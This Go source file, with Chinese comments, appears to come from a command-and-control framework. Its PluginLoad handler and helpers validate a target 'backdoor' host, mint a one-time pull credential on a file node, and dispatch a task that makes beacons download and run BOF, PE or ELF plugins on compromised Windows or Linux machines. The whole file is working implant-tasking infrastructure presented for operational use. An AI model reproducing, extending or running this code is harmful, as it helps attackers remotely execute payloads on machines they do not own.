package api

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"strings"
	"time"

	"github.com/gin-gonic/gin"
	"google.golang.org/grpc/codes"
	"google.golang.org/grpc/status"

	"xuantong/internal/master/registry"
	"xuantong/pkg/model"
	"xuantong/sdk/pluginsdk"
	pb "xuantong/sdk/proto"
	"xuantong/sdk/workersdk"
)

// ---------- 插件下发（经 http_bind_worker 中转） ----------
//
// 编排口径与注入链路一致：操作员显式选择文件管理节点 → master 先完成全部
// 前置校验（节点、插件、主机、参数）→ 确认插件对象存在 → 铸发绑定该对象的
// 单次 PULL 凭据 → 下发 0xA8。
//
// 校验顺序固定为「节点 → 插件元数据 → 主机 → 参数包 → 对象存在 → 凭据 → 下发」：
// 任何一步不通过都不铸凭据、不下发任务。文件节点三类凭据共用一张有上限的
// 内存授权表，把纯输入校验放在铸凭据之前，避免非法请求挤掉正在等待被控端
// 取件的有效凭据。
//
// 任务内容格式（Beacons 按此解析）：
//
//	beacon_addr|credential|filetype|executor|param
//
// 第 2 段是文件节点铸造的临时拉取凭据：插件拉取与其它文件类任务一样必须持
// 有效凭据（按对象 key 直取的免凭据路径已下线）。
// param 放最后，允许包含分隔符。filetype=="bof" 时 executor 段是入口符号，
// param 段是 base64(bof_pack 字节)；非 BOF 插件的 param 仍为字符串。
func (h *Handler) PluginLoad(c *gin.Context) {
	var params struct {
		HostId   string `json:"hostid"`
		PluginId string `json:"pluginid"`
		// Fileworker 是操作员选定的文件管理节点（本次插件对象的取件来源），必填。
		Fileworker string          `json:"fileworker"`
		Params     json.RawMessage `json:"params"`
	}
	c.ShouldBindJSON(&params)
	if params.HostId == "" || params.PluginId == "" {
		failJSON(c, 400, "参数错误！")
		return
	}
	fileworker := strings.TrimSpace(params.Fileworker)
	if fileworker == "" {
		// 兼容旧控制台：节点名走查询串。新控制台一律放请求体。
		fileworker = strings.TrimSpace(fileWorkerQuery(c))
	}
	if fileworker == "" {
		failJSON(c, 400, "请先选择文件管理节点")
		return
	}

	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()

	// 1) 节点：必须是已添加的文件节点、支持凭据握手、上报了数据面地址。
	fw, features, code, msg := h.resolvePluginFileWorker(fileworker)
	if code != 0 {
		failJSON(c, code, msg)
		return
	}
	// 2) 插件元数据：插件必须登记在所选节点上。
	meta, code, msg := h.pluginMeta(ctx, fw.Name, params.PluginId)
	if code != 0 {
		failJSON(c, code, msg)
		return
	}
	// 3) 主机：在线、平台与服务端能力匹配。
	info, code, msg := h.checkPluginHost(ctx, params.HostId, meta, features)
	if code != 0 {
		failJSON(c, code, msg)
		return
	}
	// 4) 参数包：纯输入校验，必须在铸凭据之前完成。
	content, code, msg := h.buildPluginContent(meta, params.Params)
	if code != 0 {
		failJSON(c, code, msg)
		return
	}
	// 5) 对象存在：元数据在、对象被清理时不把任务发出去。
	if code, msg := h.confirmPluginObject(ctx, fw.Name, meta.Key); code != 0 {
		failJSON(c, code, msg)
		return
	}
	// 6) 凭据：只有前面全部通过才铸发一次性秘密。
	grant, err := h.grantPluginPull(ctx, fw.Name, meta.Key, meta.Filename, credentialTTL(info.SleepTime))
	if err != nil {
		failJSON(c, 500, "文件节点授权失败："+err.Error())
		return
	}
	// 7) 下发：0xA8 五段内容格式不变。
	body := strings.Join([]string{
		grant.BeaconAddr, grant.Credential, content.Filetype, content.Executor, content.Param,
	}, "|")
	h.task(c, params.HostId, "0xA8", body)
}

// pluginContent 是本次请求现场生成的 0xA8 后三段（文件类型 / 执行方式 / 参数）。
type pluginContent struct {
	Filetype string
	Executor string
	Param    string
}

// resolvePluginFileWorker 解析操作员选定的文件管理节点。
//
// 节点是本轮插件对象的取件来源：必须已添加、类别为 file、自述凭据握手能力、
// 且配置了数据面公开地址——缺任何一项都会让后续拉取必然失败。
func (h *Handler) resolvePluginFileWorker(name string) (*model.Worker, []string, int, string) {
	fw, err := h.Registry.ResolveFile(name)
	if err != nil {
		return nil, nil, 400, "所选文件管理节点不可用：" + err.Error()
	}
	fm := workersdk.ParseFileMeta(fw.MetaJSON)
	if !hasFeature(fm.Features, workersdk.FeatureCredHandshakeV1) {
		return nil, nil, 400, "所选文件节点不支持凭据握手，请升级节点并在节点管理执行一次探活"
	}
	if strings.TrimSpace(fm.PublicAddrBeacon) == "" {
		return nil, nil, 400, "所选文件节点未上报数据面地址，请检查节点配置"
	}
	return fw, fm.Features, 0, ""
}

// pluginFile 是插件在文件 worker 的元数据视图。
type pluginFile struct {
	Key      string
	Name     string
	Filename string
	Filetype string
	Executor string
	Manifest string
	// Arch 是插件包声明的架构（extra 第 7 段），未声明为空串。
	Arch string
}

// pluginMeta 按插件 id 从所选文件 worker 取元数据，并校验它确实属于该节点。
func (h *Handler) pluginMeta(ctx context.Context, fileworker, pluginID string) (*pluginFile, int, string) {
	var list *pb.ListFileMetaRsp
	err := h.Registry.CallFile(ctx, fileworker, func(client pb.FileWorkerServiceClient) error {
		var err error
		list, err = client.ListFileMeta(ctx, &pb.ListFileMetaReq{Kind: pb.FileMetaKind_FILE_META_PLUGIN})
		return err
	})
	if err != nil {
		return nil, 500, "查询插件信息失败：" + err.Error()
	}
	for _, item := range list.GetItems() {
		if item.Id != pluginID {
			continue
		}
		// Extra 格式：pluginname|filetype|executor|version|author|descript|arch|category
		parts := strings.Split(item.Extra, "|")
		if len(parts) < 3 {
			return nil, 400, "插件元数据格式不符，请重新加工插件"
		}
		// 第 7 段是插件声明的架构：存量插件记录与未声明架构的插件该段为空，
		// 此时 master 跳过架构前置校验，由后端按插件真实字节校验。
		arch := ""
		if len(parts) > 6 {
			arch = strings.TrimSpace(parts[6])
		}
		return &pluginFile{
			Key: item.Key, Name: parts[0], Filename: item.Filename,
			Filetype: parts[1], Executor: parts[2], Manifest: item.Manifest,
			Arch: arch,
		}, 0, ""
	}
	return nil, 400, "插件不存在或不属于所选文件节点"
}

// checkPluginHost 校验目标主机：在线、平台匹配，且后门支持文件面凭据握手。
//
// 平台按插件类型分派：BOF 只支持 Windows amd64，ELF 只支持 Linux；其它
// （历史 exe 插件）不做平台限制，行为与改造前一致。
func (h *Handler) checkPluginHost(ctx context.Context, hostID string, meta *pluginFile, features []string) (*pb.HostInfoMsg, int, string) {
	var info *pb.HostInfoMsg
	if err := h.callHost(ctx, hostID, func(client pb.ListenerWorkerServiceClient) error {
		var err error
		info, err = client.GetHostInfo(ctx, &pb.HostIdReq{HostId: hostID})
		return err
	}); err != nil || info == nil {
		// 主机不在归属节点的台账里（已移除 / 从未上线）时按业务错误返回，
		// 不要与「节点不可达」混成 500：前者是操作员可纠正的输入问题。
		if errors.Is(err, registry.ErrHostNotFound) || status.Code(err) == codes.NotFound {
			return nil, 400, "主机不存在或已离线"
		}
		return nil, 500, "查询主机信息错误"
	}
	if !info.Online {
		return nil, 400, "主机不在线"
	}
	switch strings.ToLower(strings.TrimSpace(meta.Filetype)) {
	case "bof":
		if !strings.EqualFold(info.OsType, "windows") {
			return nil, 400, "仅支持 Windows x64 主机加载 BOF"
		}
		if !strings.EqualFold(info.Cpu, "amd64") {
			cpu := strings.TrimSpace(info.Cpu)
			if cpu == "" {
				cpu = "未知"
			}
			return nil, 400, "仅支持 x64 主机加载 BOF（目标架构：" + cpu + "）"
		}
	case "pe":
		if !strings.EqualFold(info.OsType, "windows") || !strings.EqualFold(info.Cpu, "amd64") {
			return nil, 400, "仅支持 Windows x64 主机加载 PE 插件"
		}
		if !hasHostCap(info, capBofPeV1) {
			return nil, 400, "目标后门不支持 PE 插件加载，请重新编译并部署载荷后重试"
		}
	case "elf":
		if !strings.EqualFold(info.OsType, "linux") {
			return nil, 400, "仅支持 Linux 主机加载 ELF 插件"
		}
		// 架构前置比对：插件声明了架构且与目标主机不符时拒绝下发。
		// 未声明架构时跳过——后端会以插件真实字节为准再校验一次。
		if arch := pluginsdk.NormalizeArch(meta.Arch); arch != "" && !strings.EqualFold(info.Cpu, arch) {
			cpu := strings.TrimSpace(info.Cpu)
			if cpu == "" {
				cpu = "未知"
			}
			return nil, 400, "插件架构(" + arch + ")与目标主机(" + cpu + ")不符"
		}
	}
	if !hasHostCap(info, capFileCredHandshake) {
		return nil, 400, "目标后门不支持凭据握手，请重新编译并部署载荷后重试"
	}
	if !hasFeature(features, workersdk.FeatureCredHandshakeV1) {
		return nil, 400, "所选文件节点不支持凭据握手，请升级节点并在节点管理执行一次探活"
	}
	return info, 0, ""
}

// buildPluginContent 校验插件清单与参数，返回本次请求的 0xA8 后三段。
//
// BOF 与 PE 的清单解析与 bof_pack 打包都在这里完成（两者同构：第 4 段入口、
// 第 5 段 base64 参数）；失败调用方尚未铸发凭据。
func (h *Handler) buildPluginContent(meta *pluginFile, raw json.RawMessage) (pluginContent, int, string) {
	if ft := strings.ToLower(strings.TrimSpace(meta.Filetype)); ft == "bof" || ft == "pe" {
		if strings.TrimSpace(meta.Manifest) == "" {
			return pluginContent{}, 400, "文件节点未提供 manifest，请升级 fileworker"
		}
		manifest, err := pluginsdk.ParseManifest([]byte(meta.Manifest))
		if err != nil {
			return pluginContent{}, 400, "插件 manifest 非法：" + err.Error()
		}
		values, err := decodeBOFValues(raw)
		if err != nil {
			return pluginContent{}, 400, err.Error()
		}
		packed, err := pluginsdk.Pack(manifest, values)
		if err != nil {
			return pluginContent{}, 400, err.Error()
		}
		return pluginContent{
			Filetype: ft,
			Executor: manifest.Entry,
			Param:    base64.StdEncoding.EncodeToString(packed),
		}, 0, ""
	}

	param := ""
	if len(raw) > 0 && strings.TrimSpace(string(raw)) != "null" {
		if err := json.Unmarshal(raw, &param); err != nil {
			return pluginContent{}, 400, "非 BOF 插件参数必须是字符串"
		}
	}
	return pluginContent{
		Filetype: meta.Filetype,
		Executor: meta.Executor,
		Param:    param,
	}, 0, ""
}

// confirmPluginObject 确认插件对象确实落在所选节点的 plugin 分区。
//
// GrantTransfer(PULL) 自己也会校验对象存在，但它的错误与凭据表满、授权失败
// 混在一起。提前 StatObject 能把「插件对象没了」单独说清楚，也让「先校验后
// 铸凭据」的边界可测试。
func (h *Handler) confirmPluginObject(ctx context.Context, fileworker, key string) (int, string) {
	var info *pb.ObjectInfoMsg
	err := h.Registry.CallFile(ctx, fileworker, func(client pb.FileWorkerServiceClient) error {
		var err error
		info, err = client.StatObject(ctx, &pb.StatObjectReq{
			Bucket: bucketPlugin,
			Key:    key,
		})
		return err
	})
	if err != nil {
		return 500, "确认插件对象失败：" + err.Error()
	}
	if info == nil || !info.GetOk() || info.GetSize() <= 0 {
		return 400, "插件对象不存在或已删除，请重新上传并加工插件"
	}
	return 0, ""
}

// grantPluginPull 铸发绑定插件对象的单次 PULL 凭据。
func (h *Handler) grantPluginPull(ctx context.Context, fileworker, key, filename string, ttl int64) (*pb.GrantTransferRsp, error) {
	var rsp *pb.GrantTransferRsp
	err := h.Registry.CallFile(ctx, fileworker, func(client pb.FileWorkerServiceClient) error {
		var err error
		rsp, err = client.GrantTransfer(ctx, &pb.GrantTransferReq{
			Direction:  pb.TransferDirection_TRANSFER_PULL,
			Bucket:     bucketPlugin,
			ObjectKey:  key,
			Filename:   filename,
			TtlSeconds: ttl,
		})
		return err
	})
	if err != nil {
		return nil, err
	}
	if rsp == nil || !rsp.GetOk() {
		msg := "申请插件拉取凭据失败"
		if rsp != nil && rsp.GetMessage() != "" {
			msg = rsp.GetMessage()
		}
		return nil, fmt.Errorf("%s", msg)
	}
	if rsp.GetBeaconAddr() == "" {
		return nil, fmt.Errorf("文件节点未配置数据面公开地址")
	}
	return rsp, nil
}

// decodeBOFValues 解析 BOF 参数对象（非对象输入返回可读错误）。
func decodeBOFValues(raw json.RawMessage) (map[string]any, error) {
	s := strings.TrimSpace(string(raw))
	if s == "" || s == "null" {
		return nil, nil
	}
	if strings.HasPrefix(s, `"`) {
		return nil, fmt.Errorf("BOF 参数必须是对象")
	}
	var values map[string]any
	if err := json.Unmarshal(raw, &values); err != nil {
		return nil, fmt.Errorf("BOF 参数格式错误")
	}
	return values, nil
}
